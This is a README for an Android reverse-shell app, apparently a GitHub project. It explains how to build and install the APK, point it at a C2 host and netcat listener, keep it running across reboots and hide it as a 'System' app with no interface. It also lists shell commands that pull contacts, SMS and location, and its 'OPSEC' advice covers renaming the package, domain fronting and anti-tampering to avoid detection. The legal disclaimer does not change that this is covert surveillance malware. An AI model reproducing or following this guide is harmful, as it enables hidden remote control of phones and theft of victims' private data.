# 🔄 Android Reverse Shell

[![Version](https://img.shields.io/badge/version-4.0-blue.svg)](https://github.com/kellywafula980-afk/Android-reverse-shell)
[![Android](https://img.shields.io/badge/Android-8%2B-brightgreen.svg)](https://developer.android.com)
[![License](https://img.shields.io/badge/license-MIT-red.svg)](LICENSE)
[![Build](https://img.shields.io/badge/build-passing-success.svg)](https://github.com/kellywafula980-afk/Android-reverse-shell)

A powerful, stealthy reverse shell implementation for Android devices (8+) and Waydroid containers, designed for authorized security testing and penetration testing engagements.

---

## ⚠️ LEGAL DISCLAIMER

**This tool is for educational purposes and authorized security testing ONLY.**
- Only use on devices you own or have explicit written permission to test
- Unauthorized access to devices is illegal and unethical
- The author assumes no liability for misuse of this software
- By using this software, you agree to comply with all applicable laws

---

## ✨ Features

- **Persistent Background Service** - Auto-reconnects if connection drops
- **Boot Persistence** - Automatically starts on device boot
- **Foreground Service** - Avoids being killed by Android's memory manager
- **Netcat Compatible** - Works with standard `nc` listeners
- **Multiple Communication Channels** - C2Service and ShellService
- **Extensive Permissions** - Contacts, SMS, Location, Camera, Storage, etc.
- **Stealth Mode** - No UI, runs silently in background
- **Auto-Reconnect** - Retries connection every 10 seconds if lost
- **Waydroid Compatible** - Tested and working on Waydroid containers

---

## 📋 Requirements

- Android 8.0 (API 26) or higher
- Internet connection
- ADB (for installation) or ability to install APKs
- Java 11+ for building
- Android SDK (for building from source)

---

## 🚀 Quick Start

### Installation via ADB

```bash
# Download the APK from releases or build yourself
adb install app-debug.apk

# Or install with specific options
adb install -r app-debug.apk



Building from Source
bash
# Clone the repository
git clone https://github.com/kellywafula980-afk/Android-reverse-shell.git
cd Android-reverse-shell

# Build the APK
./gradlew clean assembleDebug

# The APK will be at:
# app/build/outputs/apk/debug/app-debug.apk
Starting the Reverse Shell
On your C2 server (attacker machine):

bash
# Start netcat listener
nc -lvnp 4444
On the target Android device:

bash
# Method 1: Launch Main Activity
adb shell am start -n com.revshell/.MainActivity

# Method 2: Start service directly
adb shell am startservice -n com.revshell/.C2Service

# Method 3: Using monkey (if ADB not available)
adb shell monkey -p com.revshell 1

# Method 4: Manual launch from device
# Tap the "System" app in your app drawer
🔧 Configuration
Change C2 Server IP/Port
Edit app/src/main/java/com/revshell/C2Service.java:

java
private static final String C2_HOST = "192.168.240.1";  // Change this
private static final int C2_PORT = 4444;               // Change this
Add Custom Permissions
Edit app/src/main/AndroidManifest.xml:

xml
<uses-permission android:name="android.permission.YOUR_PERMISSION_HERE" />
📱 Available Commands
Once connected, you have a full shell on the Android device:

bash
# System Information
id                          # User ID and groups
whoami                      # Current user
getprop ro.build.version.release  # Android version
getprop ro.product.model    # Device model

# File System Navigation
ls -la                      # List files
cd /sdcard                  # Navigate to storage
pwd                         # Print working directory

# Network Commands
ip addr show                # Show network interfaces
netstat -an                 # Show network connections
ping -c 3 google.com        # Test connectivity

# Process Management
ps -A                       # List all processes
top -n 1                    # Show system stats

# Data Extraction
content query --uri content://contacts/people/  # Read contacts
content query --uri content://sms/inbox         # Read SMS
content query --uri content://locations         # Get location

# File Operations
cat /system/build.prop      # Read system properties
echo "text" > file.txt      # Write to file
🎯 Use Cases (Authorized Only)
Penetration Testing - Testing Android security controls

Red Team Exercises - Simulating real attacker behavior

Security Research - Understanding Android malware techniques

CTF Competitions - Capture The Flag challenges

Waydroid Testing - Container security assessments

🛡️ OPSEC Considerations
For authorized testing, consider:

Change package name to avoid detection

bash
# Edit app/build.gradle
applicationId "com.legitimate.app"
Use encryption for C2 communication

Implement domain fronting for C2 hiding

Use certificate pinning for HTTPS C2

Add anti-tampering checks

🐛 Troubleshooting
Connection Issues
Problem: No connection received

bash
# Check if service is running
adb shell ps | grep revshell

# Check app logs
adb logcat | grep -E "C2Service|revshell"

# Verify network connectivity
adb shell ping YOUR_C2_IP
Problem: Permission denied errors

bash
# Grant all permissions
adb shell pm grant com.revshell android.permission.INTERNET
adb shell pm grant com.revshell android.permission.FOREGROUND_SERVICE
Problem: App keeps closing

bash
# Disable battery optimization
adb shell dumpsys deviceidle whitelist +com.revshell
🔄 Persistence Methods
The app maintains persistence through:

Boot Receiver - Starts automatically on device reboot

Foreground Service - Hard for Android to kill

Auto-Reconnect - Re-establishes connection if lost

Sticky Service - Restarts if killed

📊 Performance Impact
CPU Usage: ~1-2% when idle

Memory Usage: ~30-50 MB

Network Usage: Minimal (only when sending commands/output)

Battery Impact: Negligible

🔐 Security Features
Foreground Notification (Android 8+ requirement)

Sticky Service for reliability

Error Handling to prevent crashes

Background Threads for non-blocking operations

🤝 Contributing
Contributions are welcome! Please ensure:

Code is tested on Android 8+

No malicious intent in contributions

Documentation is updated

Security features are maintained

📄 License
This project is licensed under the MIT License - see the LICENSE file for details.

💰 Support the Project
If you find this tool useful for your authorized security work, consider supporting continued development:

Bitcoin (BTC)
text
bc1qc856kms3cu6gu4rujpvzahl6j2ez5lr4h429ne
Ethereum (ETH)
text
0x6c627F19a867B4587Ec6274b0cc39c69BF358948
Your support helps maintain and improve this security tool.

⭐ Star History
If you use this tool in authorized testing, please star the repository to show your support!

📞 Contact & Support
GitHub Issues: For bug reports and feature requests

Security Issues: Report vulnerabilities privately via GitHub

General Questions: Open a discussion thread

🙏 Acknowledgments
Android Open Source Project

Waydroid container team

Information security community

Remember: With great power comes great responsibility. Use this tool ethically and legally.

Made with 🔒 for security professionals

text

